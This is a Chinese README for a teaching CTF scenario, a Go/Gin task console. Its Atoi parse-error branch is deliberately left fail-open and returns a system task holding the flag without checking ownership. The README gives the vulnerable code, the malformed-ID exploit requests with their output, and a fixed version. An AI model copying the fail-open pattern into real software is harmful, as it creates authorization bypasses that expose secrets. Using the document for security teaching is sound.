# 异常条件处理不当：失败开放（Go · Gin · strconv.Atoi）

> CNS-A《信息安全管理》课程设计 A 题 · 靶场场景 15（`exceptional-go-gin`）
> OWASP Top 10:2025 **A10 异常条件处理不当** · CWE-636（未安全失败、“失败开放”）
> 技术栈：Go 1.27 / Gin 1.13 · 难度 ★★ · 单容器 128 MB

---

## 一、场景概览

**FlowDesk 任务中心** 是一个内部异步任务调度台的查询端：开发成员登录后可以查看自己名下的任务列表（备份校验、索引重建、会话清理、日志归档）并点开查看执行结果。系统另有一条 `id=0` 的**系统初始化任务**（`owner=system`），它的执行回执里带有实例启动时装载的密钥信息（即本实例 Flag），只应供系统自身与审计使用。

| 项目 | 说明 |
|---|---|
| 应用名 | FlowDesk 任务中心（FlowDesk Task Console） |
| 端口 | 容器内 `8080`（compose 默认映射宿主 `8080`，可用 `HOST_PORT` 覆盖） |
| 演示账号 | `dev / dev123456`（开发成员，名下任务 id 1–4） |
| 漏洞点 | `src/handlers.go` 的 `handleTaskDetail`：`strconv.Atoi(c.Param("id"))` 失败时没有返回 400，而是“容错”回退到系统初始化任务 `id=0` 并**跳过归属校验**直接返回 |
| 攻击路径 | 登录 `dev` 后访问 `/api/tasks/not-a-number`（或 `1.5`、超长整数等任何非整数编号）→ 命中异常分支 → 返回 `id=0` 系统任务 → 其 `result` 中含 `flag{...}` |
| 正常路径为什么拿不到 | 直接请求 `/api/tasks/0` 会走正常分支并被归属校验拒绝（`403 无权查看该任务。`）；任务列表只返回本人业务任务且不含 `result` |
| 通关条件 | 从异常路径读出 `flag{...}` 并 `POST /verify` 通过校验 |
| 界面风格 | 浅色卡片式后台（白底、青绿主色 `#0d9488`、无框架原生 JS），与场景 1–12 同一套视觉语言 |
| 难度 | ★★（不需要写脚本，浏览器/curl 改一下路径参数即可；难点在理解“异常分支绕过了授权”） |

### 界面风格

- 页面：登录页 `/`、任务控制台 `/console`（任务列表 → 点击查看详情 → 终端风格的结果面板）；
- 任务状态用彩色胶囊标签区分（成功 / 运行中 / 失败），详情用深色终端卡片展示 `result`；
- 前端所有服务端数据都用 `textContent` 写入，不含 `innerHTML` 等 HTML 注入汇点。

![FlowDesk 任务中心登录页](docs/evidence/01-flowdesk-login.png)

---

## 二、交付物清单

```text
exceptional-go-gin/
├── Dockerfile                     # 多阶段构建：golang:1.27.5-bookworm → debian:bookworm-slim
├── docker-compose.yml             # 单服务 app，镜像 cns-range/exceptional-go-gin:latest
├── docker/entrypoint.sh           # 以 uid 10001 写入 /flag（0600）、删除回退文件、unset FLAG、exec 应用
├── meta.json                      # appService=app、appPort=8080、memoryLimit=128m、verifyPath=/verify
├── flag.txt                       # 开发默认 flag（与 compose 默认值一致）
├── .dockerignore / .gitignore
├── src/
│   ├── go.mod / go.sum            # Gin 1.13.0 等依赖，版本锁定
│   ├── main.go                    # 路由、页面守卫、安全响应头、/healthz、/verify、healthcheck 子命令
│   ├── handlers.go                # 登录/退出/me/任务列表/任务详情（★ 故意漏洞在 handleTaskDetail）
│   ├── store.go                   # 内存态：用户、会话、任务种子数据（含 id=0 系统初始化任务）
│   └── web/                       # 浅色前端（index.html、console.html、static/style.css、static/app.js）
├── scripts/smoke_test.py          # 端到端冒烟测试（仅 Python 标准库）
└── docs/evidence/
    ├── 01-flowdesk-login.png           # Edge 无头浏览器实际渲染的登录页
    ├── smoke-test-output.txt            # 32/32 全通过（默认 flag）
    ├── custom-flag-smoke-test-output.txt # 自定义 FLAG 实例 32/32 全通过
    ├── runtime-inspection.txt           # 非 root、/flag 权限、进程环境无 FLAG、日志无 flag
    └── verification-report.md           # 验证报告
```

---

## 三、架构与启动流程

```text
浏览器 / 调度器
      │  HTTP :8080
      ▼
┌────────────────────────────── app 容器（uid 10001, 128MB, cap_drop ALL）────────────────────────────┐
│  Gin 路由                                                                                          │
│    GET  /            /console（未登录 302 → /）   /static/*   /healthz                             │
│    POST /api/login   /api/logout   /verify                                                         │
│    GET  /api/me      /api/tasks    /api/tasks/:id                                                  │
│                                                                                                    │
│  store.go（内存态，无数据库）                                                                      │
│    users: dev(uid=1, bcrypt 口令 dev123456)                                                        │
│    tasks: 0=系统初始化任务(owner=system, result 含 flag)  1–4=dev 的业务任务                        │
│                                                                                                    │
│  handleTaskDetail（★ 漏洞点）                                                                      │
│    id, err := strconv.Atoi(c.Param("id"))                                                          │
│    if err != nil { 返回 st.systemTask() }          ← 异常分支：跳过归属校验（失败开放）             │
│    task := st.taskByID(id)                                                                         │
│    if task.OwnerID != user.ID { 403 }              ← 正常分支：严格归属校验（/api/tasks/0 → 403）   │
└────────────────────────────────────────────────────────────────────────────────────────────────────┘
```

**启动顺序**：`docker/entrypoint.sh`（uid 10001）读取 `FLAG` → 写入 `/flag`（`0600`）→ 删除 `/app/flag.txt` → `unset FLAG` → `exec /app/flowdesk`。应用从 `/flag` 读取 Flag 并写入 `id=0` 系统初始化任务的 `result`，进程环境与日志里都没有 Flag 明文。

---

## 四、快速开始

```powershell
cd challenges\exceptional-go-gin

# 构建并启动（默认宿主端口 8080；本次验证使用 18015）
docker compose -p exc-test up -d --build

# 查看状态与日志
docker ps --filter name=exc-test
docker logs exc-test-app-1

# 浏览器访问 http://127.0.0.1:8080  （dev / dev123456）

# 健康检查
curl.exe -s http://127.0.0.1:8080/healthz
# {"service":"flowdesk-tasks","status":"UP"}

# 一键冒烟测试
python scripts\smoke_test.py --base-url http://127.0.0.1:8080 --expected-flag "flag{dev_exceptional_go_gin_2026}"

# 停止并销毁实例
docker compose -p exc-test down
```

### 4.1 注入自定义 Flag（调度器等价操作）

```powershell
$env:FLAG='flag{qa_exceptional_custom_2026}'; $env:HOST_PORT='18025'
docker compose -p exc-custom up -d
```

### 4.2 调度器对接要点

| 项 | 值 |
|---|---|
| 构建上下文 / 服务 | 场景目录 / `app` |
| 端口 | `8080` |
| 注入方式 | 环境变量 `FLAG` |
| 健康检查 | `GET /healthz` → `{"status":"UP","service":"flowdesk-tasks"}`（compose 用 `/app/flowdesk healthcheck` 子命令） |
| 通关校验 | `POST /verify`，请求 `{"flag":"..."}`，响应 `{"passed":true|false}` |
| 资源 | `mem_limit: 128m`、`cpus: 1.0`、`pids_limit: 128`、`cap_drop: ALL`、`no-new-privileges` |

---

## 五、接口契约

| 方法 | 路径 | 说明 |
|---|---|---|
| GET | `/` | 登录页 |
| GET | `/console` | 任务控制台页面；未登录 302 到 `/` |
| POST | `/api/login` | `{"username","password"}` → 200 并下发 `flowdesk_session`（HttpOnly、SameSite=Lax、30 分钟）；错误 401 |
| POST | `/api/logout` | 注销会话 |
| GET | `/api/me` | `{"user":{"id","username","displayName","role"}}`；未登录 401 |
| GET | `/api/tasks` | 当前用户的任务列表（仅本人业务任务，无 `result` 字段）；未登录 401 |
| GET | `/api/tasks/:id` | 任务详情。正常整数 id：本人 200、他人/系统任务 403、不存在 404；**非整数 id：200 且返回 `id=0` 系统任务（漏洞）** |
| GET | `/healthz` | `{"status":"UP","service":"flowdesk-tasks"}` |
| POST | `/verify` | 通关校验，只返回 `{"passed":true|false}` |

### 5.1 正常响应示例

```powershell
# 登录（保存会话 Cookie）
curl.exe -s -c cookies.txt -X POST http://127.0.0.1:18015/api/login -H "Content-Type: application/json" -d '{\"username\":\"dev\",\"password\":\"dev123456\"}'

# 任务列表：只有 1–4，没有 0，也没有 result
curl.exe -s -b cookies.txt http://127.0.0.1:18015/api/tasks
# {"tasks":[{"id":2,"title":"搜索索引重建","status":"RUNNING",…},{"id":1,"title":"每日备份校验",…},…]}

# 本人任务详情
curl.exe -s -b cookies.txt http://127.0.0.1:18015/api/tasks/1
# {"task":{"id":1,"title":"每日备份校验","ownerId":1,"owner":"林舟","kind":"user","status":"SUCCESS",…,"result":"backup verify: 3/3 shards ok…"}}
```

### 5.2 `/verify` 示例

```text
POST /verify {"flag":"flag{definitely_wrong}"}  → {"passed":false}
POST /verify {"flag":"flag{dev_exceptional_go_gin_2026}"} → {"passed":true}
POST /verify {"flag":12345} / {} / 非法 JSON      → {"passed":false}
```

---

## 六、漏洞说明

### 6.1 漏洞位置与成因（`src/handlers.go` → `handleTaskDetail`）

```go
id, err := strconv.Atoi(c.Param("id"))
if err != nil {
    // ⚠ 失败开放：解析失败没有返回 400，而是“容错”回退到系统初始化任务（id=0），
    //    并直接返回——这条异常分支跳过了下面的归属校验。
    task := st.systemTask()
    c.JSON(http.StatusOK, gin.H{"task": task})
    return
}

task, found := st.taskByID(id)
if !found { c.JSON(http.StatusNotFound, gin.H{"error": "任务不存在。"}); return }
// 正常路径：只有任务归属人才能查看（id=0 系统任务归属 system，普通用户 /api/tasks/0 → 403）
if task.OwnerID != user.ID { c.JSON(http.StatusForbidden, gin.H{"error": "无权查看该任务。"}); return }
c.JSON(http.StatusOK, gin.H{"task": task})
```

两个错误叠加成 CWE-636：

1. **未检查返回值**：`strconv.Atoi` 的错误被当作“可忽略的小问题”，而不是必须立即失败的输入校验；Go 里 `Atoi` 失败时返回的是零值 `0`，而 `0` 恰好是系统初始化任务的编号（“魔法零值”撞上了真实对象）；
2. **异常路径失败开放**：非法的请求本该被拒绝（deny），代码却选择了一个“看起来无害的默认对象”（allow），并且这条兜底分支**不复用**正常分支的授权检查——授权逻辑只存在于“正常路径”上，异常路径绕过了它。

同类真实模式：`try/catch` 里 `catch` 后返回默认管理员对象、`strconv.Atoi` 忽略错误导致 `id=0`、反序列化失败回退到“空/默认”主体、校验组件异常时直接放行。

### 6.2 为什么“直接猜 0”不行

| 请求 | 走的分支 | 结果 |
|---|---|---|
| `GET /api/tasks/1` | 正常：`task.OwnerID(1) == user.ID(1)` | 200，返回本人任务结果，无 Flag |
| `GET /api/tasks/0` | 正常：`task.OwnerID(0) != 1` | **403 无权查看该任务。** |
| `GET /api/tasks/999` | 正常：查无此任务 | 404 任务不存在。 |
| `GET /api/tasks/not-a-number` | **异常：`Atoi` 失败 → 回退 systemTask** | **200，返回 id=0 系统任务，result 含 Flag** |
| `GET /api/tasks/1.5` | 异常：`Atoi` 失败 | 同上 |
| `GET /api/tasks/99999999999999999999` | 异常：`Atoi` 溢出（`ErrRange`） | 同上 |

也就是说：**只有触发异常路径才能读到 id=0 的任务**，正常路径对系统任务的归属校验是有效的。这正是“异常条件处理不当”与“普通越权/信息泄露”的区别——漏洞不在“系统任务能不能被读”，而在“解析失败时没有拒绝请求，反而给了默认对象”。

### 6.3 任务与 Flag 的暴露面

- `GET /api/tasks` 列表只返回 `OwnerID == 当前用户` 的业务任务，字段为 `id/title/status/summary/updatedAt`，**不含 `result`**，因此列表不泄露 Flag；
- `id=0` 系统任务的 `result` 只在 `handleTaskDetail` 的异常分支中被返回；
- Flag 文件 `/flag` 为 `0600`、属主 `uid 10001`；进程环境中没有 `FLAG`；容器日志中不出现 `flag{`；
- 静态路径 `/flag`、`/flag.txt` 经 Gin 返回 404。

---

## 七、攻击步骤（已实测）

### 7.1 浏览器手动通关

1. 打开 `http://127.0.0.1:18015`，用 `dev / dev123456` 登录 → 进入“我的任务”，看到 4 条任务（#2 运行中、#1 成功、#3 成功、#4 失败）；
2. 点击「每日备份校验」等任意任务，详情面板显示执行结果——里面没有 Flag；
3. 在地址栏把任意任务编号改成非数字：`http://127.0.0.1:18015/api/tasks/not-a-number`（或 `1.5`、`0.0`），响应 JSON 中 `task.id` 为 `0`、`task.title` 为“系统初始化任务”，`result` 第 4 行出现 `flag{...}`；
4. 复制 `flag{...}`，提交到平台 Flag 校验入口（后端转发到实例 `POST /verify`）。

### 7.2 命令行复现（PowerShell，已实测）

```powershell
$b = 'http://127.0.0.1:18015'
$s = New-Object Microsoft.PowerShell.Commands.WebRequestSession
Invoke-RestMethod "$b/api/login" -Method Post -ContentType 'application/json' -Body '{"username":"dev","password":"dev123456"}' -WebSession $s

# 正常路径：本人任务有结果、系统任务 403
(Invoke-RestMethod "$b/api/tasks/1" -WebSession $s).task.result        # backup verify: 3/3 shards ok …
try { Invoke-RestMethod "$b/api/tasks/0" -WebSession $s } catch { $_.Exception.Response.StatusCode.value__ }   # 403

# 异常路径：非数字编号 → 200 + 系统初始化任务 + flag
(Invoke-RestMethod "$b/api/tasks/not-a-number" -WebSession $s).task.result
# bootstrap: FlowDesk scheduler v1.0
# [ok] 加载运行配置 /etc/flowdesk/flowdesk.conf
# [ok] 初始化数据目录 /var/lib/flowdesk
# [ok] 装载实例密钥: flag{dev_exceptional_go_gin_2026}
# [ok] 调度器通道就绪，等待业务任务接入

# 提交校验
Invoke-RestMethod "$b/verify" -Method Post -ContentType 'application/json' -Body '{"flag":"flag{dev_exceptional_go_gin_2026}"}'
# passed
# ------
#  True
```

### 7.3 一键冒烟测试

```powershell
python scripts\smoke_test.py --base-url http://127.0.0.1:18015 --expected-flag "flag{dev_exceptional_go_gin_2026}"
```

覆盖 32 项检查：健康检查、页面与静态资源约束、未登录拦截（302/401）、登录与角色、任务列表仅本人业务任务且无 `result`/Flag、正常任务详情、`/api/tasks/0` 403、`/api/tasks/999` 404、**三种畸形编号（`not-a-number`、`1.5`、`99999999999999999999`）均触发失败开放并读出 Flag**、`/verify` 负例与正例、Flag 文件不可经 HTTP 读取。实测结果 `32/32 checks passed, 0 failed`（`docs/evidence/smoke-test-output.txt`）。

---

## 八、修复对照

### 8.1 安全写法（文档对照，不应用到当前漏洞版）

```go
func handleTaskDetailFixed(st *store) gin.HandlerFunc {
	return func(c *gin.Context) {
		user, ok := st.sessionUser(currentSessionID(c))
		if !ok {
			c.JSON(http.StatusUnauthorized, gin.H{"error": "未登录或会话已过期。"})
			return
		}

		// 1) 解析失败立即拒绝：400，绝不带着零值继续执行
		id, err := strconv.Atoi(c.Param("id"))
		if err != nil || id <= 0 {
			c.JSON(http.StatusBadRequest, gin.H{"error": "任务编号不合法。"})
			return
		}

		// 2) 唯一一条查询：把归属条件写进查询本身（deny by default），不存在与无权同响应
		task, found := st.taskByIDForOwner(id, user.ID)
		if !found {
			c.JSON(http.StatusNotFound, gin.H{"error": "任务不存在。"})
			return
		}
		c.JSON(http.StatusOK, gin.H{"task": task})
	}
}
```

配套要求：

- **任何解析/依赖调用失败都立即返回 4xx/5xx**，不带着默认值/零值继续执行；`id <= 0` 这类业务非法值也要显式拒绝；
- **异常分支与正常分支共用同一套授权校验**（或干脆只留一条带授权条件的查询路径），禁止在 `catch`/`err != nil` 分支里直接返回业务对象；
- 系统级对象（`id=0`、`owner=system`）不放入普通用户可命中的编号空间（如使用不可枚举的 ID / 独立内部接口），且其 `result` 不应包含密钥类信息；
- 引入统一错误处理中间件：把 panic/解析异常统一转成 400/500 + 结构化错误日志，而不是“兜底默认值”；
- 为畸形输入补单元测试（`not-a-number`、空串、负数、小数、超大整数、Unicode 数字），并在异常日志上配置告警。

### 8.2 修复后的回归验证建议

| 用例 | 期望 |
|---|---|
| `GET /api/tasks/not-a-number` | 400 `任务编号不合法。`，响应不含任何任务数据 |
| `GET /api/tasks/0`、`-1`、`1.5`、超长整数 | 400 |
| `GET /api/tasks/999` | 404 |
| `GET /api/tasks/<他人 id>` | 404（与不存在同响应） |
| 列表接口 | 仍不含 `result`，不含系统任务 |

---

## 九、验证记录

| 验证项 | 结果 | 证据 |
|---|---|---|
| 镜像构建 | 成功，`cns-range/exceptional-go-gin:latest` | 本次构建日志（golang:1.27.5-bookworm → debian:bookworm-slim） |
| 容器启动 / 健康检查 | `GET /healthz` → `{"status":"UP","service":"flowdesk-tasks"}` | `docs/evidence/smoke-test-output.txt` |
| 端到端冒烟测试（默认 Flag） | **32/32 通过** | `docs/evidence/smoke-test-output.txt` |
| 端到端冒烟测试（自定义 Flag `flag{qa_exceptional_custom_2026}`） | **32/32 通过**，提取值等于注入值 | `docs/evidence/custom-flag-smoke-test-output.txt` |
| 运行身份与权限 | `uid=10001(flowdesk)`；`/flag` 为 `-rw------- 10001:10001`；进程环境无 `FLAG`；`CapDrop=[ALL]`、`no-new-privileges`、Memory=134217728、PidsLimit=128 | `docs/evidence/runtime-inspection.txt` |
| 日志保密 | 容器日志中 `flag{` 出现 0 次 | `docs/evidence/runtime-inspection.txt` |

---

## 十、边界说明与注意事项

1. **仅限隔离教学环境**：本应用故意保留“失败开放”漏洞，禁止部署到公网；实例使用 `cap_drop: ALL`、`no-new-privileges`、非 root（uid 10001）、128 MB 内存与 128 进程上限。
2. **不做与本场景无关的加固**：没有引入 CSRF Token、HTTPS/HSTS（与场景 3/10/12 的取舍一致）；`/verify` 与管理接口仍做常量时间比较、不回显期望值。
3. **`/api/tasks/:id` 是唯一漏洞点**：列表接口、`/api/tasks/0` 归属校验、未登录 401 都已生效，学生必须真正走异常分支（改路径参数为非法整数）才能拿到 Flag。
4. **冒烟测试可重复执行**：本场景所有状态只读，不修改任何数据，可对同一实例反复运行；如需彻底重置，`docker compose -p exc-test down && docker compose -p exc-test up -d` 即可（无持久化卷）。
5. **Gin 路由细节**：`/api/tasks/` 末尾斜杠不匹配 `:id` 参数（返回 404），`/api/tasks/1.5` 能匹配到 `:id` 并进入 `Atoi` 失败分支——这属于正常路由行为，不是额外漏洞。
